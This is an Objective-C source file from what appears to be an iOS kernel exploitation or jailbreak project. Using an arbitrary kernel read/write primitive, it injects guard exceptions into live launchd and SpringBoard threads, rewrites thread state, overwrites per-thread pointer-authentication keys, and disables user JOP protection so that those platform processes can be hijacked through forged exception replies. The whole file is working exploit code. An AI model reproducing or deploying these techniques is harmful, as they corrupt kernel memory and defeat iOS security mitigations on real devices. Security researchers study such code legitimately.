//
//  Thread.m
//  Cyanide
//
//  Created by seo on 4/4/26.
//
//  Parts of this file adapt Terminus code, which remains under GPL-3.0.
//  Copyright (C) 2026 Terminus contributors. Adapted since 2026-12-26.
//  See Cyanide/terminus/NOTICE-Terminus.txt.
//

#import "Thread.h"

#import <Foundation/Foundation.h>
#import "../kexploit/kutils.h"
#import "../kexploit/krw.h"
#import "../kexploit/ksafe.h"
#import "../kexploit/kernel_session.h"
#import "../kexploit/offsets.h"
#import "../kexploit/terminus_backend.h"

// xnu-10002.81.5/osfmk/kern/ast.h
#define AST_GUARD               0x1000

// xnu-10002.81.5/osfmk/kern/thread.h
#define TH_IN_MACH_EXCEPTION    0x8000          /* Thread is currently handling a mach exception */

// xnu-11417.140.69/bsd/sys/reason.h
#define OS_REASON_GUARD         23
// mach/exception_types.h EXC_GUARD. The Terminus 24B156 RemoteCall guard
// injection stores EXC_GUARD in mach_exc_info.exception_type; storing 0
// (EXC_BAD_ACCESS) delivers the guard code as the wrong exception and lets
// SpringBoard's main thread die instead of parking on our exception port.
#define TERMINUS_EXC_GUARD_TYPE 12

// Terminus H12/H18 carriers: the max store needs both 32-bit lanes of the
// target qword to be nonzero; the exact store is the route for a value with a
// zero lane. The generic kwrite32/kwrite64 paths (DarkSword's 32-byte socket
// window) were the source of the "terminus write failed" in
// inject_guard_exception: thread+0x3a8 is {os_reason, exception_type} with
// exception_type=0, so the qword has a zero high lane. Keep the old writes on
// DarkSword and pick the Terminus carrier per qword here.
static int thread_write_qword_compat(uint64_t addr, uint64_t value)
{
    if (!terminus_backend_is_active()) return -1;
    if ((value & 0xffffffffULL) && (value >> 32)) {
        return terminus_backend_kmax64(addr, value);
    }
    return terminus_backend_kwrite64_exact(addr, value);
}

static int thread_write_u32_compat(uint64_t addr, uint32_t value)
{
    if (!terminus_backend_is_active()) return -1;
    // 8-byte read-modify-write: preserve the neighboring 32-bit lane, then
    // choose max vs exact for the resulting qword.
    uint64_t aligned = addr & ~7ULL;
    uint32_t shift = (uint32_t)((addr & 7ULL) * 8);
    uint64_t old = kread64(aligned);
    uint64_t q = (old & ~(0xffffffffULL << shift)) |
                 ((uint64_t)value << shift);
    return thread_write_qword_compat(aligned, q);
}

bool inject_guard_exception(uint64_t thread, uint64_t code)
{
    if (!is_kaddr_valid(thread_get_t_tro(thread)))
    {
        printf("[%s:%d] got invalid tro of thread, not injecting exception since thread is dead", __FUNCTION__, __LINE__);
        return false;
    }

    // All-or-nothing (round 8): launchd threads churn, and a thread freed
    // BETWEEN the caller's validation and these writes takes the writes into a
    // freed threads-zone element (panic-full-2026-09-29-215904). Snapshot the
    // pre-write state, write, then VERIFY every field — on any mismatch,
    // restore the pre-write values and report failure loudly, so a partial
    // arm can never persist.
    {
        uint32_t oldReason = kread32(thread + off_thread_mach_exc_info_os_reason);
        uint32_t oldType   = kread32(thread + off_thread_mach_exc_info_exception_type);
        uint64_t oldCode   = kread64(thread + off_thread_mach_exc_info_code);
        uint32_t oldAst    = kread32(thread + off_thread_ast);

        if (terminus_backend_is_active()) {
            // H12 carriers are slow ANE model loads. The target thread is
            // running: if AST_GUARD lands before the guard-info readback, the
            // thread can consume the guard and enter exception delivery while
            // we are still verifying it. The 04:53 run read AST_GUARD=0 and
            // "rolled back" a guard that had actually fired, which then took
            // SpringBoard down with it. Verify every guard-info field BEFORE
            // signalling the thread, then set AST_GUARD last and let the trap
            // itself be the proof. Do not read AST_GUARD back afterwards.
            thread_write_qword_compat(
                thread + off_thread_mach_exc_info_os_reason,
                ((uint64_t)TERMINUS_EXC_GUARD_TYPE << 32) |
                    (uint64_t)OS_REASON_GUARD);
            thread_write_qword_compat(
                thread + off_thread_mach_exc_info_code, code);
            uint32_t nowReason = kread32(thread + off_thread_mach_exc_info_os_reason);
            uint32_t nowType = kread32(thread + off_thread_mach_exc_info_exception_type);
            uint64_t nowCode = kread64(thread + off_thread_mach_exc_info_code);
            if (nowReason != OS_REASON_GUARD ||
                nowType != TERMINUS_EXC_GUARD_TYPE || nowCode != code) {
                printf("[%s:%d] Terminus guard-info verify failed thread %#llx: "
                       "reason %#x/%#x type %#x/%#x code %#llx/%#llx; restored\n",
                       __FUNCTION__, __LINE__, thread, oldReason, nowReason,
                       oldType, nowType, oldCode, nowCode);
                thread_write_qword_compat(
                    thread + off_thread_mach_exc_info_os_reason,
                    ((uint64_t)oldType << 32) | oldReason);
                thread_write_qword_compat(
                    thread + off_thread_mach_exc_info_code, oldCode);
                return false;
            }
            int astR = thread_write_u32_compat(
                thread + off_thread_ast, oldAst | AST_GUARD);
            if (astR != 0) {
                printf("[%s:%d] Terminus AST carrier returned %d for thread "
                       "%#llx — guard info left in place; the trap may still "
                       "fire\n", __FUNCTION__, __LINE__, astR, thread);
            }
            printf("[%s:%d] Terminus guard info verified; AST_GUARD written "
                   "for thread %#llx\n", __FUNCTION__, __LINE__, thread);
            return true;
        }

        thread_write_u32_compat(thread + off_thread_mach_exc_info_os_reason,
                                OS_REASON_GUARD);
        thread_write_u32_compat(thread + off_thread_mach_exc_info_exception_type, 0);
        thread_write_qword_compat(thread + off_thread_mach_exc_info_code, code);
        thread_write_u32_compat(thread + off_thread_ast, oldAst | AST_GUARD);

        if (kread32(thread + off_thread_mach_exc_info_os_reason) != OS_REASON_GUARD ||
            kread32(thread + off_thread_mach_exc_info_exception_type) != 0 ||
            kread64(thread + off_thread_mach_exc_info_code) != code ||
            !(kread32(thread + off_thread_ast) & AST_GUARD)) {
            printf("[%s:%d] PARTIAL-WRITE ROLLBACK on thread %#llx — verify "
                   "failed (thread freed mid-arm?); pre-write state restored\n",
                   __FUNCTION__, __LINE__, thread);
            {
                thread_write_qword_compat(
                    thread + off_thread_mach_exc_info_os_reason,
                    ((uint64_t)oldType << 32) | oldReason);
            }
            thread_write_qword_compat(thread + off_thread_mach_exc_info_code, oldCode);
            thread_write_u32_compat(thread + off_thread_ast, oldAst);
            return false;
        }
    }
    return true;
}

bool clear_guard_exception(uint64_t thread)
{
    // Round 16: validity + ownership gates. The un-arm runs on timeout/
    // abandon/stop — possibly seconds after arming — and launchd threads die
    // in between. The slot may be FREED (a kread on a trimmed zone page
    // faults the kernel synchronously — the copy_validate class) or REUSED by
    // another live thread (a kwrite then corrupts an object we do not own).
    // So: gate the reads, then gate the WRITE on the read-back proving this
    // slot still carries OUR arm. A live thread we armed keeps AST_GUARD set
    // until we clear it, so the ownership check never skips a real un-arm —
    // the 195243-class orphaned-guard contract is preserved.
    if (!is_kaddr_valid(thread)) {
        printf("[%s:%d] un-arm skipped: thread %#llx not a kernel pointer\n",
               __FUNCTION__, __LINE__, thread);
        return false;
    }
    uint32_t span = MAX(off_thread_ast + 4,
                    off_thread_mach_exc_info_code + 8);
    // The ksafe map is a snapshot taken when it was brought up (e.g. by the
    // Process Viewer). A thread created after that -- like the SpringBoard
    // threads armed for a later File Browser unlock -- reads as "not mapped"
    // although it is live and armed; skipping its un-arm left the guard
    // pending, and SpringBoard died of that EXC_GUARD (INVALID_RIGHT) seconds
    // later (SpringBoard-2026-10-10-151450). A skipped un-arm of a live thread
    // is a certain crash, so refresh the snapshot and re-check before
    // skipping; only a thread still unmapped in a fresh snapshot is skipped.
    if (ksafe_available() && !kaddr_is_mapped(thread, span)) {
        (void)ksafe_refresh();   // rate-limited; a refresh just done counts too
        if (!kaddr_is_mapped(thread, span)) {
            printf("[%s:%d] un-arm skipped: thread %#llx outside the ksafe map "
                   "even after a refresh — no deref\n",
                   __FUNCTION__, __LINE__, thread);
            ksafe_describe(thread, span);
            return false;
        }
        printf("[%s:%d] thread %#llx mapped after a ksafe refresh — un-arming\n",
               __FUNCTION__, __LINE__, thread);
    }
    krw_op_error_clear();   // sticky/process-wide — reflect only THIS read
    uint32_t ast = kread32(thread + off_thread_ast);
    if (krw_op_error()) {
        // The read zero-filled: we cannot tell armed from reused. Writing on
        // unverifiable state risks corrupting a reused slot (and the write
        // would fail safe anyway while the sockets are down). Loud, because a
        // LIVE armed thread we could not un-arm is the 195243-class
        // detonator.
        printf("[%s:%d] UN-ARM UNVERIFIABLE on thread %#llx — ast read "
               "zero-filled (KRW op-error); NOT writing. If the thread is live "
               "and armed, its guard may orphan at teardown\n",
               __FUNCTION__, __LINE__, thread);
        return false;
    }
    if (!(ast & AST_GUARD)) {
        // Not armed: already cleared, the trap was already consumed, or the
        // slot was freed/reused — nothing of ours is there, and writing would
        // touch an object we do not own. Common path for threads that already
        // trapped.
        return true;
    }

    thread_write_u32_compat(thread + off_thread_ast, ast & ~AST_GUARD);

    // Round 13: PROVE the un-arm landed. An orphaned AST_GUARD whose exc-info
    // points at a torn-down session's port is the 195243-class detonator
    // (exception to a dead port → launchd exits ~22 s later). The arm path
    // readback-verifies; the un-arm now does too, loudly.
    uint32_t astAfter = kread32(thread + off_thread_ast);
    bool cleared = !(astAfter & AST_GUARD);
    if (!cleared) {
        printf("[%s:%d] UN-ARM VERIFY FAILED on thread %#llx (ast=%#x still has "
               "AST_GUARD) — orphaned-guard risk if this session tears down\n",
               __FUNCTION__, __LINE__, thread, astAfter);
    }

    {
        if(kread32(thread + off_thread_mach_exc_info_os_reason) == OS_REASON_GUARD && kread32(thread + off_thread_mach_exc_info_exception_type) == 0) {
            {
                thread_write_qword_compat(
                    thread + off_thread_mach_exc_info_os_reason, 0);
            }
            thread_write_qword_compat(thread + off_thread_mach_exc_info_code, 0);
        }
    }
    return cleared;
}

bool thread_get_state_wrapper(mach_port_t machThread, arm_thread_state64_internal *outState)
{
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(machThread, ARM_THREAD_STATE64, (thread_state_t)outState, &count);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Unable to read thread state: 0x%x (%s)", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }
    return true;
}

bool thread_set_state_wrapper(mach_port_t machThread, uint64_t threadAddr, arm_thread_state64_internal *state)
{
    uint16_t options = 0;
    if (threadAddr) {
        options = thread_get_options(threadAddr);
        options |= TH_IN_MACH_EXCEPTION;
        thread_set_options(threadAddr, options);
    }

    kern_return_t kr = thread_set_state(machThread, ARM_THREAD_STATE64, (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Failed thread_set_state: 0x%x (%s)", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }

    if (threadAddr) {
        options &= ~TH_IN_MACH_EXCEPTION;
        thread_set_options(threadAddr, options);
    }
    return true;
}

bool thread_resume_wrapper(mach_port_t machThread)
{
    kern_return_t kr = thread_resume(machThread);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] Unable to resume thread: 0x%x (%s)\n", __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        return false;
    }
    return true;
}

// F-10: kwrite64 is fail-safe (a skipped write is silent), and a skipped key
// write means the gadget signs with the thread's PREVIOUS keys — a bad
// signature that would be replied into launchd/SpringBoard. Read both words
// back with the per-call checked read and require an exact match; false =
// do not use this thread to sign.
bool thread_set_pac_keys(uint64_t threadAddr, uint64_t keyA, uint64_t keyB)
{
    thread_write_qword_compat(threadAddr + off_thread_machine_rop_pid, keyA);
    thread_write_qword_compat(threadAddr + off_thread_machine_jop_pid, keyB);
    uint64_t gotA = 0, gotB = 0;
    if (!early_kread_checked(threadAddr + off_thread_machine_rop_pid, &gotA, sizeof(gotA)) ||
        !early_kread_checked(threadAddr + off_thread_machine_jop_pid, &gotB, sizeof(gotB))) {
        printf("[%s:%d] key read-back failed (thread 0x%llx)\n",
               __FUNCTION__, __LINE__, threadAddr);
        return false;
    }
    if (gotA != keyA || gotB != keyB) {
        printf("[%s:%d] key read-back mismatch (thread 0x%llx): A %s, B %s\n",
               __FUNCTION__, __LINE__, threadAddr,
               gotA == keyA ? "ok" : "MISMATCH", gotB == keyB ? "ok" : "MISMATCH");
        return false;
    }
    return true;
}

// iOS 27 only: bit 0 of thread.machine.arm_machine_flags. The kernel's
// machine_thread_state_convert_{to,from}_user takes a NO_PTRAUTH path for the
// target when it is set, which is what a cross-task exception reply needs for
// platform tasks (SpringBoard/launchd) whose per-task JOP key userspace cannot
// reproduce. The Terminus 24B156 RemoteCall example disables this bit before
// installing its exception actions and leaves it set.
//
// off_thread_machine_flags is non-zero only on the iOS 27 offset profile, so
// this is a no-op on 17-26.
bool thread_disable_user_jop(uint64_t threadAddr)
{
    if (!off_thread_machine_flags) return true;
    if (!is_kaddr_valid(threadAddr)) {
        printf("[RC] disable_user_jop: invalid thread %#llx\n", threadAddr);
        return false;
    }
    if (ksafe_available() &&
        !kaddr_is_mapped(threadAddr, off_thread_machine_flags + 4)) {
        printf("[RC] disable_user_jop: thread %#llx is not mapped\n", threadAddr);
        return false;
    }
    const uint32_t kDisableUserJop = 1u;
    if (terminus_backend_is_active()) {
        // H12/H18 max carrier: both 32-bit lanes must be nonzero. The high
        // lane is the padding before machine.contextData and is never read.
        // A plain 32-bit exact store is rejected on these profiles (the JOP
        // disable never lands), which wedges the RemoteCall init watchdog.
        uint64_t q = kread64(threadAddr + off_thread_machine_flags);
        uint32_t flags = (uint32_t)q;
        if (flags & kDisableUserJop) return true;
        uint64_t desired = (1ULL << 32) |
                           (uint64_t)(flags | kDisableUserJop);
        int r = terminus_backend_kmax64(
            threadAddr + off_thread_machine_flags, desired);
        uint64_t q2 = kread64(threadAddr + off_thread_machine_flags);
        if (r != 0 || !((uint32_t)q2 & kDisableUserJop)) {
            printf("[RC] disable_user_jop: max write failed thread=%#llx "
                   "r=%d flags=%#x→%#x\n",
                   threadAddr, r, flags, (uint32_t)q2);
            return false;
        }
        printf("[RC] iOS 27: disabled user JOP on thread %#llx "
               "(flags %#x→%#x pad=%#x)\n",
               threadAddr, flags, (uint32_t)q2, (uint32_t)(q2 >> 32));
        return true;
    }
    uint32_t flags = kread32(threadAddr + off_thread_machine_flags);
    if (flags & kDisableUserJop) return true;
    kwrite32(threadAddr + off_thread_machine_flags, flags | kDisableUserJop);
    uint32_t readback = kread32(threadAddr + off_thread_machine_flags);
    if (!(readback & kDisableUserJop)) {
        printf("[RC] disable_user_jop: write did not land thread=%#llx flags=%#x→%#x\n",
               threadAddr, flags, readback);
        return false;
    }
    printf("[RC] iOS 27: disabled user JOP on thread %#llx (flags %#x→%#x)\n",
           threadAddr, flags, readback);
    return true;
}
